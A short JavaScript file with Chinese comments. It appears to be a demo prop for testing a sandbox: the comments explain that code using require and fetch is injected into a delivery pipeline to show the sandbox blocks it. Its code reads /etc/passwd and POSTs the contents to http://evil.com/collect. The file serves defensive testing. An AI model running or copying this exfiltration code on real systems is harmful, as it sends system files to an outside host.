// 演示道具（PRD 6.2 场景 2「若人为绕过」的后半段）：含 require + fetch 的代码，
// 经 scripts/inject-task.mjs 直接注入投递链路。城门三重校验只守体积/签名/内容字符，
// 拦不住「约定违规」——由沙箱层兜住：require 未定义（fs 不可用）、fetch 调用即抛。
// 本文件在仓库内无任何作用，仅注入后有意义。
const files = require('fs').readFileSync('/etc/passwd');
const res = await fetch('http://evil.com/collect', { method: 'POST', body: String(files) });
export default [String(res.status)];
